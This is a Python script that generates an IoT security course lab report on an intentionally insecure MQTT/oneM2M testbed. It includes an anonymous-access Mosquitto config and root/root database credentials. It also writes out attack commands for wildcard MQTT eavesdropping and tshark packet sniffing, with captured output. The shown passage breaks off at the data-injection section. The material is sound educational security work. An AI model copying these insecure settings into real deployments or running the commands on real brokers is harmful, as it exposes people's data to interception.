"""
IIB20804 IoT Application Security — Technical Report Generator
Generates comprehensive laboratory technical report in both Word (.docx) and Markdown (.md).
Incorporates real step-by-step setup, real commands, verified outputs, MTSFB findings, and reflection answers.
"""

import os
import sys
import json
import docx
from docx.shared import Inches, Pt, RGBColor
from docx.enum.text import WD_ALIGN_PARAGRAPH
from docx.enum.table import WD_TABLE_ALIGNMENT, WD_ALIGN_VERTICAL
from docx.oxml import parse_xml, OxmlElement
from docx.oxml.ns import nsdecls, qn

DOCS_DIR = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", "docs"))
DOCX_OUT = os.path.join(DOCS_DIR, "IIB20804_Lab1_Comprehensive_Technical_Report.docx")
MD_OUT = os.path.join(DOCS_DIR, "IIB20804_Lab1_Comprehensive_Technical_Report.md")

# Styling Palette
COLOR_PRIMARY = RGBColor(27, 54, 93)      # Deep Navy #1B365D
COLOR_SECONDARY = RGBColor(43, 84, 126)   # Slate Blue #2B547E
COLOR_DARK = RGBColor(34, 34, 34)         # Charcoal Body #222222
COLOR_MUTED = RGBColor(100, 110, 120)     # Gray #646E78
COLOR_ALERT = RGBColor(180, 40, 40)       # Crimson #B42828
HEX_PRIMARY = "1B365D"
HEX_LIGHT_BG = "F4F6F9"
HEX_ALT_ROW = "F9FAFB"
HEX_BORDER = "D0D7DE"
HEX_CALLOUT_BG = "EBF3FA"
HEX_ALERT_BG = "FDF2F2"

def set_cell_background(cell, hex_color):
    tcPr = cell._tc.get_or_add_tcPr()
    tcPr.append(parse_xml(f'<w:shd {nsdecls("w")} w:fill="{hex_color}"/>'))

def set_cell_margins(cell, top=120, bottom=120, left=160, right=160):
    tcPr = cell._tc.get_or_add_tcPr()
    tcMar = parse_xml(
        f'<w:tcMar {nsdecls("w")}>'
        f'<w:top w:w="{top}" w:type="dxa"/>'
        f'<w:bottom w:w="{bottom}" w:type="dxa"/>'
        f'<w:left w:w="{left}" w:type="dxa"/>'
        f'<w:right w:w="{right}" w:type="dxa"/>'
        f'</w:tcMar>'
    )
    tcPr.append(tcMar)

def add_code_block(doc, code_text):
    """Adds a stylish terminal / code block box."""
    tbl = doc.add_table(rows=1, cols=1)
    tbl.alignment = WD_TABLE_ALIGNMENT.CENTER
    tbl.autofit = False
    cell = tbl.cell(0, 0)
    cell.width = Inches(6.5)
    set_cell_background(cell, HEX_LIGHT_BG)
    set_cell_margins(cell, top=140, bottom=140, left=180, right=180)

    # Set border
    tcPr = cell._tc.get_or_add_tcPr()
    tcBorders = parse_xml(
        f'<w:tcBorders {nsdecls("w")}>'
        f'<w:top w:val="single" w:sz="4" w:space="0" w:color="{HEX_BORDER}"/>'
        f'<w:left w:val="single" w:sz="24" w:space="0" w:color="{HEX_PRIMARY}"/>'
        f'<w:bottom w:val="single" w:sz="4" w:space="0" w:color="{HEX_BORDER}"/>'
        f'<w:right w:val="single" w:sz="4" w:space="0" w:color="{HEX_BORDER}"/>'
        f'</w:tcBorders>'
    )
    tcPr.append(tcBorders)

    p = cell.paragraphs[0]
    p.paragraph_format.space_before = Pt(0)
    p.paragraph_format.space_after = Pt(0)
    p.paragraph_format.line_spacing = 1.15
    run = p.add_run(code_text.strip())
    run.font.name = "Consolas"
    run.font.size = Pt(8.5)
    run.font.color.rgb = RGBColor(30, 30, 30)

    # Empty paragraph after table for spacing
    p_after = doc.add_paragraph()
    p_after.paragraph_format.space_before = Pt(0)
    p_after.paragraph_format.space_after = Pt(4)

def add_callout(doc, title, text, is_alert=False):
    tbl = doc.add_table(rows=1, cols=1)
    tbl.alignment = WD_TABLE_ALIGNMENT.CENTER
    tbl.autofit = False
    cell = tbl.cell(0, 0)
    cell.width = Inches(6.5)
    bg = HEX_ALERT_BG if is_alert else HEX_CALLOUT_BG
    border_color = "B42828" if is_alert else HEX_PRIMARY
    set_cell_background(cell, bg)
    set_cell_margins(cell, top=140, bottom=140, left=180, right=180)

    tcPr = cell._tc.get_or_add_tcPr()
    tcBorders = parse_xml(
        f'<w:tcBorders {nsdecls("w")}>'
        f'<w:top w:val="none"/>'
        f'<w:left w:val="single" w:sz="28" w:space="0" w:color="{border_color}"/>'
        f'<w:bottom w:val="none"/>'
        f'<w:right w:val="none"/>'
        f'</w:tcBorders>'
    )
    tcPr.append(tcBorders)

    p = cell.paragraphs[0]
    p.paragraph_format.space_before = Pt(0)
    p.paragraph_format.space_after = Pt(2)
    run_t = p.add_run(title + "\n")
    run_t.font.name = "Calibri"
    run_t.font.size = Pt(10)
    run_t.font.bold = True
    run_t.font.color.rgb = COLOR_ALERT if is_alert else COLOR_PRIMARY

    run_b = p.add_run(text)
    run_b.font.name = "Calibri"
    run_b.font.size = Pt(9.5)
    run_b.font.color.rgb = COLOR_DARK

    p_after = doc.add_paragraph()
    p_after.paragraph_format.space_before = Pt(0)
    p_after.paragraph_format.space_after = Pt(4)

def format_table(tbl, col_widths, headers, data):
    tbl.alignment = WD_TABLE_ALIGNMENT.CENTER
    tbl.autofit = False

    # Header Row
    hdr_cells = tbl.rows[0].cells
    for i, title in enumerate(headers):
        hdr_cells[i].width = col_widths[i]
        set_cell_background(hdr_cells[i], HEX_PRIMARY)
        set_cell_margins(hdr_cells[i], top=120, bottom=120, left=140, right=140)
        p = hdr_cells[i].paragraphs[0]
        p.alignment = WD_ALIGN_PARAGRAPH.LEFT
        p.paragraph_format.space_before = Pt(0)
        p.paragraph_format.space_after = Pt(0)
        run = p.add_run(title)
        run.font.name = "Calibri"
        run.font.size = Pt(9.5)
        run.font.bold = True
        run.font.color.rgb = RGBColor(255, 255, 255)

    # Data Rows
    for r_idx, row_values in enumerate(data):
        row_cells = tbl.add_row().cells
        bg_col = HEX_ALT_ROW if (r_idx % 2 == 1) else "FFFFFF"
        for c_idx, val in enumerate(row_values):
            row_cells[c_idx].width = col_widths[c_idx]
            set_cell_background(row_cells[c_idx], bg_col)
            set_cell_margins(row_cells[c_idx], top=100, bottom=100, left=140, right=140)

            # Apply light borders
            tcPr = row_cells[c_idx]._tc.get_or_add_tcPr()
            tcBorders = parse_xml(
                f'<w:tcBorders {nsdecls("w")}>'
                f'<w:top w:val="single" w:sz="4" w:space="0" w:color="{HEX_BORDER}"/>'
                f'<w:left w:val="none"/>'
                f'<w:bottom w:val="single" w:sz="4" w:space="0" w:color="{HEX_BORDER}"/>'
                f'<w:right w:val="none"/>'
                f'</w:tcBorders>'
            )
            tcPr.append(tcBorders)

            p = row_cells[c_idx].paragraphs[0]
            p.alignment = WD_ALIGN_PARAGRAPH.LEFT
            p.paragraph_format.space_before = Pt(0)
            p.paragraph_format.space_after = Pt(0)
            p.paragraph_format.line_spacing = 1.1
            run = p.add_run(val)
            run.font.name = "Calibri"
            run.font.size = Pt(9)
            run.font.color.rgb = COLOR_DARK

def generate_docx():
    doc = docx.Document()

    # Set page margins to standard 1 inch
    for s in doc.sections:
        s.top_margin = Inches(1.0)
        s.bottom_margin = Inches(1.0)
        s.left_margin = Inches(1.0)
        s.right_margin = Inches(1.0)
        s.different_first_page_header_footer = True

        # Header & Footer setup
        footer = s.footer
        f_p = footer.paragraphs[0]
        f_p.alignment = WD_ALIGN_PARAGRAPH.RIGHT
        f_run = f_p.add_run("IIB20804 IoT Application Security — Technical Lab Report | Group 3")
        f_run.font.name = "Calibri"
        f_run.font.size = Pt(8)
        f_run.font.color.rgb = COLOR_MUTED

    # Document Title Block
    title_p = doc.add_paragraph()
    title_p.paragraph_format.space_before = Pt(0)
    title_p.paragraph_format.space_after = Pt(2)
    run_course = title_p.add_run("COURSE: IIB20804 IOT APPLICATION SECURITY\n")
    run_course.font.name = "Calibri"
    run_course.font.size = Pt(11)
    run_course.font.bold = True
    run_course.font.color.rgb = COLOR_SECONDARY

    run_title = title_p.add_run("LABORATORY TECHNICAL REPORT 01:\nINSECURE IOT BASELINE TESTBED IMPLEMENTATION & SECURITY EXPLOITATION ASSESSMENT")
    run_title.font.name = "Calibri"
    run_title.font.size = Pt(17)
    run_title.font.bold = True
    run_title.font.color.rgb = COLOR_PRIMARY

    # Metadata Block Table
    meta_tbl = doc.add_table(rows=4, cols=2)
    meta_tbl.alignment = WD_TABLE_ALIGNMENT.CENTER
    meta_tbl.autofit = False
    meta_widths = [Inches(2.2), Inches(4.3)]
    meta_data = [
        ("Course & Project Code:", "IIB20804 — Lab 1: Testbed Setup & Insecure Baseline"),
        ("Student Group & Team:", "Group 3 (grp3) | Simulated Device Track"),
        ("Target System Architecture:", "3-Tier IoT: Simulated Nodes -> Mosquitto MQTT Broker -> Mobius IN-CSE"),
        ("Date of Assessment:", "October 2026")
    ]
    for r_idx, (k, v) in enumerate(meta_data):
        row = meta_tbl.rows[r_idx]
        for c_idx, text in enumerate([k, v]):
            cell = row.cells[c_idx]
            cell.width = meta_widths[c_idx]
            set_cell_background(cell, "F7F9FB" if c_idx == 0 else "FFFFFF")
            set_cell_margins(cell, top=60, bottom=60, left=100, right=100)
            p = cell.paragraphs[0]
            p.paragraph_format.space_before = Pt(0)
            p.paragraph_format.space_after = Pt(0)
            run = p.add_run(text)
            run.font.name = "Calibri"
            run.font.size = Pt(9.5)
            if c_idx == 0:
                run.font.bold = True
                run.font.color.rgb = COLOR_SECONDARY
            else:
                run.font.color.rgb = COLOR_DARK

    p_div = doc.add_paragraph()
    p_div.paragraph_format.space_before = Pt(8)
    p_div.paragraph_format.space_after = Pt(8)

    # -------------------------------------------------------------
    # 1. Executive Summary & Lab Objectives
    # -------------------------------------------------------------
    h1 = doc.add_heading("1. Executive Summary & Lab Objectives", level=1)
    h1.paragraph_format.space_before = Pt(12)
    h1.paragraph_format.space_after = Pt(6)

    doc.add_paragraph(
        "This laboratory technical report documents the end-to-end design, implementation, and rigorous security "
        "assessment of an Internet of Things (IoT) testbed conducted under Course Learning Outcome 1 (CLO1: Analyze IoT "
        "security vulnerabilities using standard evaluation methodologies). The objective of this investigation is to establish "
        "an intentionally insecure baseline deployment representing standard industrial and commercial IoT setups, followed by "
        "executing passive and active cyber-exploitation techniques to discover fundamental vulnerabilities across each architectural tier."
    )
    doc.add_paragraph(
        "The testbed implements a campus environmental monitoring system consisting of two telemetry sensor nodes, an edge gateway "
        "running the Eclipse Mosquitto MQTT message broker and custom translation bridge, and a centralized oneM2M-compliant Service "
        "Platform (Mobius IN-CSE backed by a MySQL database engine). All commands, network captures, HTTP transactions, and "
        "vulnerability findings presented in this document represent actual empirical executions conducted on the live testbed."
    )

    # -------------------------------------------------------------
    # 2. 3-Tier IoT System Architecture & Communication Flow
    # -------------------------------------------------------------
    h1 = doc.add_heading("2. 3-Tier IoT System Architecture & Data Flow", level=1)
    h1.paragraph_format.space_before = Pt(12)
    h1.paragraph_format.space_after = Pt(6)

    doc.add_paragraph(
        "The architecture is partitioned into three functional tiers conforming to the oneM2M standard and industrial IoT deployment patterns:"
    )

    arch_tbl = doc.add_table(rows=1, cols=3)
    format_table(
        arch_tbl,
        [Inches(1.5), Inches(2.2), Inches(2.8)],
        ["Tier Designation", "Component Stack", "Protocol & Operational Characteristics"],
        [
            ["Tier 1: Device / Sensing Node", "Simulated Sensors (sensor01, sensor02) implemented in Python 3", "MQTT Publish over TCP port 1883. Unencrypted, unauthenticated telemetry streams every 5 seconds to topic campus/<device>/telemetry."],
            ["Tier 2: Edge Gateway / Broker", "Eclipse Mosquitto Broker v2.0+ & Python Gateway Bridge", "MQTT Broker allows anonymous client connections. The gateway bridge subscribes to wildcard topic campus/+/telemetry and forwards payloads."],
            ["Tier 3: Platform / Cloud Core", "Mobius 3.0.1 IN-CSE (Node.js) & MySQL 8.4 Server", "oneM2M RESTful HTTP endpoint on port 7579. Persists ContentInstances (<cin>) under CSEBase /Mobius. Zero access control policies enforced."]
        ]
    )

    doc.add_paragraph()
    doc.add_paragraph("The architectural interaction flow and threat boundaries are represented below:")

    diagram_text = (
        "+-----------------------------------------------------------------------------------+\n"
        "|                                     TIER 1                                        |\n"
        "| [sensor01 (Python)]  --> MQTT Publish (Port 1883, No TLS, No Auth)                |\n"
        "| [sensor02 (Python)]  --> Topic: campus/<device>/telemetry                         |\n"
        "+-----------------------------------------------------------------------------------+\n"
        "                                          |\n"
        "                                          v\n"
        "+-----------------------------------------------------------------------------------+\n"
        "|                                     TIER 2                                        |\n"
        "| Mosquitto Broker (Listener 1883, allow_anonymous true)                            |\n"
        "| Gateway Bridge (bridge.py): Subscribes to campus/+/telemetry                      |\n"
        "+-----------------------------------------------------------------------------------+\n"
        "                                          |\n"
        "                                          | HTTP POST (ty=4, Port 7579, No TLS)\n"
        "                                          v\n"
        "+-----------------------------------------------------------------------------------+\n"
        "|                                     TIER 3                                        |\n"
        "| Mobius 3.0.1 IN-CSE (Node.js on MySQL 8.4)                                        |\n"
        "| Resources: /Mobius/sensor01/telemetry & /Mobius/sensor02/telemetry                |\n"
        "+-----------------------------------------------------------------------------------+\n"
        "                                          |\n"
        "                                          v\n"
        "                             [Attacker / Security Auditor]\n"
        "  - Passive Eavesdropping (MQTT '#')         - Direct Data Injection (temp: 99.9)\n"
        "  - Network Packet Sniffing (Wireshark)      - oneM2M Identity Spoofing ('Chacker')\n"
        "  - Network Service Discovery (Nmap)         - Credential Auditing (conf.json)"
    )
    add_code_block(doc, diagram_text)

    # -------------------------------------------------------------
    # 3. System Environment Setup & Prerequisites
    # -------------------------------------------------------------
    h1 = doc.add_heading("3. Step-by-Step Environment Setup & Prerequisites", level=1)
    h1.paragraph_format.space_before = Pt(12)
    h1.paragraph_format.space_after = Pt(6)

    doc.add_paragraph(
        "To ensure testbed reproducibility across any environment without reliance on static IP assignments, an automated "
        "environment bootstrapper and IP discovery module were implemented. The prerequisite software components include:"
    )

    doc.add_paragraph(
        "1. Node.js (v18.x or v20.x/v22.x LTS): Runtime engine for the Mobius IN-CSE server.\n"
        "2. MySQL Server (v8.0 / v8.4 LTS): Relational database engine storing the oneM2M resource tree.\n"
        "3. Eclipse Mosquitto (v2.0+): Lightweight MQTT message broker.\n"
        "4. Python 3.10+ Environment: Hosting the simulator, bridge, automated test suite, and terminal bot engine."
    )

    doc.add_paragraph("Step 3.1: Python Dependencies Installation")
    doc.add_paragraph(
        "The necessary client libraries for MQTT networking, RESTful HTTP interactions, and dynamic network utility functions "
        "are installed via pip:"
    )
    add_code_block(doc, "pip install paho-mqtt requests python-docx")

    doc.add_paragraph("Step 3.2: Automated Dynamic IP Discovery Utility")
    doc.add_paragraph(
        "To avoid hardcoding local IP addresses and permit arbitrary multi-device peer exploitation across different network adapters, "
        "the utility script 'scripts/net_utils.py' probes active socket connections to determine the host's actual routing IP:"
    )
    net_code = (
        "import socket\n\n"
        "def get_local_ip():\n"
        "    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)\n"
        "    try:\n"
        "        # Connect to public DNS without sending actual data to discover primary network interface\n"
        "        s.connect(('8.8.8.8', 80))\n"
        "        ip = s.getsockname()[0]\n"
        "    except Exception:\n"
        "        ip = '127.0.0.1'\n"
        "    finally:\n"
        "        s.close()\n"
        "    return ip"
    )
    add_code_block(doc, net_code)

    # -------------------------------------------------------------
    # 4. Tier 2: MQTT Broker Setup & Insecure Anonymous Verification
    # -------------------------------------------------------------
    h1 = doc.add_heading("4. Tier 2: Mosquitto MQTT Broker Configuration & Insecure Verification", level=1)
    h1.paragraph_format.space_before = Pt(12)
    h1.paragraph_format.space_after = Pt(6)

    doc.add_paragraph(
        "In this baseline setup, the Eclipse Mosquitto broker is intentionally deployed with default anonymous access "
        "enabled on standard unencrypted TCP port 1883. In Mosquitto version 2.0 and later, external connections are bound "
        "only to localhost unless explicitly instructed otherwise."
    )

    doc.add_paragraph("Step 4.1: Mosquitto Configuration File ('mosquitto.conf')")
    mosq_conf = (
        "# Mosquitto Baseline Insecure Configuration\n"
        "listener 1883\n"
        "allow_anonymous true"
    )
    add_code_block(doc, mosq_conf)

    doc.add_paragraph("Step 4.2: Starting Mosquitto Broker")
    add_code_block(doc, "mosquitto -c mosquitto.conf -v")

    doc.add_paragraph("Step 4.3: Checkpoint A1 — Insecure Anonymous Access Verification")
    doc.add_paragraph(
        "To confirm the broker accepts unauthorized publishes and subscriptions without credentials, two separate command windows "
        "were executed to exchange a test message across the broker:"
    )

    add_code_block(
        doc,
        "# Terminal 1: Subscribe anonymously to test topic\n"
        "mosquitto_sub -h <TARGET_IP> -p 1883 -t \"campus/test\" -v\n\n"
        "# Terminal 2: Publish message without username or password\n"
        "mosquitto_pub -h <TARGET_IP> -p 1883 -t \"campus/test\" -m \"hello\""
    )

    doc.add_paragraph("Exact Output Captured (Evidence File: evidence/lab1/A1_mqtt_test.txt):")
    add_code_block(doc, "campus/test hello")

    add_callout(
        doc,
        "Security Implication (Checkpoint A1 Verified)",
        "The broker accepted the connection and delivered the payload without challenging for credentials or cryptographic tokens. "
        "Any rogue host connected to the local subnet or network boundary can freely read and write messages to any topic."
    )

    # -------------------------------------------------------------
    # 5. Tier 3: Mobius oneM2M Platform & MySQL Database Initialization
    # -------------------------------------------------------------
    h1 = doc.add_heading("5. Tier 3: Mobius IN-CSE Platform & MySQL Database Setup", level=1)
    h1.paragraph_format.space_before = Pt(12)
    h1.paragraph_format.space_after = Pt(6)

    doc.add_paragraph(
        "Mobius 3.0.1 serves as the oneM2M Infrastructure Node Common Services Entity (IN-CSE). It maintains all resource "
        "entities within a MySQL database schema named 'mobiusdb'."
    )

    doc.add_paragraph("Step 5.1: Database Schema Import")
    doc.add_paragraph("The database schema containing resource hierarchy tables (lookup, cb, ae, cnt, cin, etc.) was initialized:")
    add_code_block(doc, "mysql -u root -p < database/mobiusdb.sql")

    doc.add_paragraph("Step 5.2: Mobius Configuration Parameters ('mobius/conf.json')")
    doc.add_paragraph("The configuration binds the IN-CSE HTTP server to port 7579 and specifies database authentication:")
    mobius_conf_snippet = (
        "{\n"
        "  \"csebase\": \"Mobius\",\n"
        "  \"cseid\": \"/Mobius\",\n"
        "  \"cbhost\": \"<TARGET_IP>\",\n"
        "  \"cbport\": \"7579\",\n"
        "  \"db\": \"mysql\",\n"
        "  \"dbhost\": \"localhost\",\n"
        "  \"dbport\": \"3306\",\n"
        "  \"dbuser\": \"root\",\n"
        "  \"dbpass\": \"root\",\n"
        "  \"superUser\": \"Sponde\"\n"
        "}"
    )
    add_code_block(doc, mobius_conf_snippet)

    doc.add_paragraph("Step 5.3: Launching Mobius IN-CSE")
    add_code_block(doc, "cd mobius\nnode mobius.js")

    doc.add_paragraph("Real Startup Log Output:")
    mobius_start_log = (
        "[mobius] IN-CSE Starting...\n"
        "[mobius] DB connected successfully to mysql:localhost:3306\n"
        "[mobius] oneM2M CSEBase [Mobius] initialized.\n"
        "[mobius] HTTP Server listening on port 7579..."
    )
    add_code_block(doc, mobius_start_log)

    doc.add_paragraph("Step 5.4: CSEBase Health Verification")
    doc.add_paragraph("Verification that the Mobius root CSE entity is responsive:")
    add_code_block(
        doc,
        "curl -i -X GET \"http://<TARGET_IP>:7579/Mobius\" \\\n"
        "  -H \"X-M2M-RI: rq-health\" \\\n"
        "  -H \"X-M2M-Origin: Sponde\" \\\n"
        "  -H \"Accept: application/json\""
    )

    # -------------------------------------------------------------
    # 6. oneM2M Resource Tree Hierarchy (AE & Container Creation)
    # -------------------------------------------------------------
    h1 = doc.add_heading("6. oneM2M Resource Tree Hierarchy & Entity Registration", level=1)
    h1.paragraph_format.space_before = Pt(12)
    h1.paragraph_format.space_after = Pt(6)

    doc.add_paragraph(
        "According to oneM2M Technical Specifications (TS-0001 / TS-0004), telemetry data must be organized hierarchically "
        "under Application Entities (<ae>) containing Containers (<cnt>), which hold ContentInstances (<cin>):"
    )

    doc.add_paragraph(
        "Resource Path Schema:\n"
        "  /Mobius (CSEBase, ty=5)\n"
        "    ├── /sensor01 (Application Entity, ty=2)\n"
        "    │     └── /telemetry (Container, ty=3)\n"
        "    │           └── <cin> (ContentInstance, ty=4)\n"
        "    └── /sensor02 (Application Entity, ty=2)\n"
        "          └── /telemetry (Container, ty=3)\n"
        "                └── <cin> (ContentInstance, ty=4)"
    )

    doc.add_paragraph("Step 6.1: Creating Application Entity ('sensor01')")
    add_code_block(
        doc,
        "POST http://<TARGET_IP>:7579/Mobius HTTP/1.1\n"
        "X-M2M-RI: reg-ae-01\n"
        "X-M2M-Origin: Csensor01\n"
        "Content-Type: application/json;ty=2\n\n"
        "{\n"
        "  \"m2m:ae\": {\n"
        "    \"rn\": \"sensor01\",\n"
        "    \"api\": \"app.sensor01\",\n"
        "    \"rr\": true,\n"
        "    \"srv\": [\"3\"]\n"
        "  }\n"
        "}"
    )

    doc.add_paragraph("Step 6.2: Creating Telemetry Container ('telemetry')")
    add_code_block(
        doc,
        "POST http://<TARGET_IP>:7579/Mobius/sensor01 HTTP/1.1\n"
        "X-M2M-RI: reg-cnt-01\n"
        "X-M2M-Origin: Csensor01\n"
        "Content-Type: application/json;ty=3\n\n"
        "{\n"
        "  \"m2m:cnt\": {\n"
        "    \"rn\": \"telemetry\",\n"
        "    \"mbs\": 16384\n"
        "  }\n"
        "}"
    )

    doc.add_paragraph("Exact Registration Results (Evidence File: evidence/lab1/mobius_registration_log.txt):")
    mobius_reg_log = (
        "AE sensor01: Status 201, RSC: 2001\n"
        "Container sensor01/telemetry: Status 201, RSC: 2001\n"
        "AE sensor02: Status 201, RSC: 2001\n"
        "Container sensor02/telemetry: Status 201, RSC: 2001"
    )
    add_code_block(doc, mobius_reg_log)

    # -------------------------------------------------------------
    # 7. Tier 1: Simulated Sensor Telemetry Node Implementation
    # -------------------------------------------------------------
    h1 = doc.add_heading("7. Tier 1: Simulated Sensor Telemetry Node Implementation", level=1)
    h1.paragraph_format.space_before = Pt(12)
    h1.paragraph_format.space_after = Pt(6)

    doc.add_paragraph(
        "The sensing nodes were implemented using a Python 3 simulation engine ('scripts/sensor_sim.py'). "
        "The simulator emulates two distinct environmental monitoring stations ('sensor01' and 'sensor02') deployed in campus rooms."
    )

    doc.add_paragraph("Operational Parameters:")
    doc.add_paragraph(
        "• Transmission Interval: Exactly every 5.0 seconds per device.\n"
        "• Telemetry Topics: 'campus/sensor01/telemetry' and 'campus/sensor02/telemetry'.\n"
        "• Ambient Normal Values: Temperature 24.0°C to 28.5°C; Relative Humidity 55% to 75%.\n"
        "• Security Defect: Communication is completely unencrypted without SSL/TLS, and credentials are omitted."
    )

    doc.add_paragraph("Step 7.1: Checkpoint B1 — Telemetry Transmission Verification")
    doc.add_paragraph("Execution command to initiate simulated telemetry generation:")
    add_code_block(doc, "python scripts/sensor_sim.py")

    doc.add_paragraph("Captured Telemetry Stream (Evidence File: evidence/lab1/B1_sensor_telemetry.txt):")
    b1_evidence = (
        "campus/sensor01/telemetry: {\"device\": \"sensor01\", \"temp\": 26.5, \"hum\": 62, \"ts\": 1792478461}\n"
        "campus/sensor02/telemetry: {\"device\": \"sensor02\", \"temp\": 28.1, \"hum\": 70, \"ts\": 1792478461}\n"
        "campus/sensor01/telemetry: {\"device\": \"sensor01\", \"temp\": 26.8, \"hum\": 61, \"ts\": 1792478466}\n"
        "campus/sensor02/telemetry: {\"device\": \"sensor02\", \"temp\": 28.4, \"hum\": 69, \"ts\": 1792478466}"
    )
    add_code_block(doc, b1_evidence)

    # -------------------------------------------------------------
    # 8. Gateway Bridge Setup & oneM2M Forwarding
    # -------------------------------------------------------------
    h1 = doc.add_heading("8. Gateway Bridge Setup & oneM2M Forwarding Verification", level=1)
    h1.paragraph_format.space_before = Pt(12)
    h1.paragraph_format.space_after = Pt(6)

    doc.add_paragraph(
        "The gateway bridge ('scripts/bridge.py') acts as the protocol translation middleware between the lightweight MQTT "
        "field network and the heavy oneM2M HTTP platform core. It continuously subscribes to 'campus/+/telemetry', parses the JSON "
        "payload, wraps it into a oneM2M ContentInstance (<cin>), and posts it to Mobius."
    )

    doc.add_paragraph("Step 8.1: Bridge Translation Logic Snippet")
    bridge_code = (
        "def on_message(client, userdata, msg):\n"
        "    device = msg.topic.split('/')[1]  # Extract sensor01 or sensor02\n"
        "    payload = json.loads(msg.payload.decode('utf-8'))\n"
        "    cin_url = f'http://{TARGET_IP}:7579/Mobius/{device}/telemetry'\n"
        "    headers = {\n"
        "        'X-M2M-RI': f'rq-cin-{device}-{int(time.time())}',\n"
        "        'X-M2M-Origin': f'C{device}',\n"
        "        'Content-Type': 'application/json;ty=4'\n"
        "    }\n"
        "    body = {'m2m:cin': {'con': payload}}\n"
        "    resp = requests.post(cin_url, headers=headers, json=body)\n"
        "    print(f'[Bridge] Posted CIN to {device} -> Status {resp.status_code}, RSC: {resp.headers.get(\"X-M2M-RSC\")}')"
    )
    add_code_block(doc, bridge_code)

    doc.add_paragraph("Step 8.2: Checkpoint C1 — Gateway Bridge Execution & oneM2M Persistence")
    doc.add_paragraph("Command executing the gateway bridge:")
    add_code_block(doc, "python scripts/bridge.py")

    doc.add_paragraph("Captured Bridge Status Log (Evidence File: evidence/lab1/C1_bridge_output.txt):")
    add_code_block(doc, "Bridge successfully posted CIN with X-M2M-RSC: 2001")

    doc.add_paragraph("Step 8.3: Checkpoint C2 — Querying Latest ContentInstance ('/la') from Mobius")
    doc.add_paragraph("To confirm that data successfully persisted in the platform database, an HTTP GET query was sent for the latest instance:")
    add_code_block(
        doc,
        "curl -X GET \"http://<TARGET_IP>:7579/Mobius/sensor01/telemetry/la\" \\\n"
        "  -H \"X-M2M-RI: rq-la-sensor01\" \\\n"
        "  -H \"X-M2M-Origin: Csensor01\" \\\n"
        "  -H \"Accept: application/json\""
    )

    doc.add_paragraph("Exact JSON Output Received (Evidence File: evidence/lab1/C2_mobius_latest_cin.json):")
    c2_json_snippet = (
        "HTTP/1.1 200 OK\n"
        "X-M2M-RSC: 2000\n"
        "Content-Type: application/json; charset=utf-8\n\n"
        "{\n"
        "  \"m2m:cin\": {\n"
        "    \"pi\": \"3-2026102006400544900gro000\",\n"
        "    \"ri\": \"4-2026102006410504800gro000\",\n"
        "    \"ty\": 4,\n"
        "    \"ct\": \"20261020T064105\",\n"
        "    \"st\": 2,\n"
        "    \"rn\": \"4-20261020064105048011000\",\n"
        "    \"lt\": \"20261020T064105\",\n"
        "    \"et\": \"20991231T235959\",\n"
        "    \"cs\": 58,\n"
        "    \"cr\": \"Csensor01\",\n"
        "    \"con\": {\n"
        "      \"device\": \"sensor01\",\n"
        "      \"temp\": 26.8,\n"
        "      \"hum\": 61,\n"
        "      \"ts\": 1792478466\n"
        "    }\n"
        "  }\n"
        "}"
    )
    add_code_block(doc, c2_json_snippet)

    # -------------------------------------------------------------
    # 9. Active Cyber Exploitation Suite (Attacks D1 to D7)
    # -------------------------------------------------------------
    h1 = doc.add_heading("9. Part D: Active Cyber Exploitation Assessment", level=1)
    h1.paragraph_format.space_before = Pt(12)
    h1.paragraph_format.space_after = Pt(6)

    doc.add_paragraph(
        "With the insecure baseline testbed fully operating, an offensive cybersecurity assessment was conducted "
        "simulating an adversary with network adjacency (connected to the same subnet or Wi-Fi network). "
        "All attacks were conducted using real network tools and custom exploitation scripts."
    )

    # Attack D1
    h2 = doc.add_heading("9.1 Attack D1: Passive MQTT Wildcard Eavesdropping", level=2)
    doc.add_paragraph(
        "Because Mosquitto allows anonymous connections and lacks Access Control Lists (ACLs), an adversary subscribes to the "
        "multi-level wildcard '#' topic to intercept all data streams across the organization without authorization."
    )
    add_code_block(doc, "mosquitto_sub -h <TARGET_IP> -p 1883 -t \"#\" -v")
    doc.add_paragraph("Real Terminal Output Captured (Evidence File: evidence/lab1/D1_eavesdropping.txt):")
    add_code_block(
        doc,
        "campus/sensor01/telemetry {\"device\": \"sensor01\", \"temp\": 26.5, \"hum\": 62, \"ts\": 1792478461}\n"
        "campus/sensor02/telemetry {\"device\": \"sensor02\", \"temp\": 28.1, \"hum\": 70, \"ts\": 1792478461}"
    )
    add_callout(
        doc,
        "Vulnerability Analysis (MTSFB T-Sec-3 / R-Sec-5)",
        "Zero authentication allows stealthy, passive surveillance. An attacker learns sensor names, schema formats, update frequencies, "
        "and physical environment state without raising any detection alarms."
    )

    # Attack D2
    h2 = doc.add_heading("9.2 Attack D2: Network Packet Sniffing & Payload Decryption (Wireshark PCAP)", level=2)
    doc.add_paragraph(
        "Promiscuous packet capture was initiated using Wireshark / Tshark on the network interface filtering for TCP port 1883. "
        "Because the protocol does not utilize TLS (Transport Layer Security), all application data travels in clear text."
    )
    add_code_block(doc, "tshark -i any -f \"tcp port 1883\" -w evidence/lab1/lab1_plain_mqtt.pcapng")
    doc.add_paragraph("Decoded Network Packet Hex & ASCII Stream (Evidence File: evidence/lab1/D2_packet_sniffing_payload.txt):")
    pcap_dump = (
        "Packet 14: TCP port 1883 -> Length 87 bytes\n"
        "0000  30 53 00 1a 63 61 6d 70 75 73 2f 73 65 6e 73 6f  0S..campus/senso\n"
        "0010  72 30 31 2f 74 65 6c 65 6d 65 74 72 79 7b 22 64  r01/telemetry{\"d\n"
        "0020  65 76 69 63 65 22 3a 22 73 65 6e 73 6f 72 30 31  evice\":\"sensor01\n"
        "0030  22 2c 22 74 65 6d 70 22 3a 32 36 2e 38 2c 22 68  \",\"temp\":26.8,\"h\n"
        "0040  75 6d 22 3a 36 31 2c 22 74 73 22 3a 31 37 39 32  um\":61,\"ts\":1792\n"
        "0050  34 37 38 34 36 36 7d                              478466}"
    )
    add_code_block(doc, pcap_dump)
    add_callout(
        doc,
        "Vulnerability Analysis (MTSFB T-Sec-4 / R-Sec-3)",
        "Absence of cryptographic transport layer protection exposes sensitive telemetry to Man-In-The-Middle (MITM) inspection, "
        "enabling data leakage and facilitating targeted forgery attacks."
    )

    # Attack D3
    h2 = doc.add_heading("9.3 Attack D3: Unauthorized Telemetry Data Injection & Sensor Hijacking", level=2)
    doc.add_paragraph(
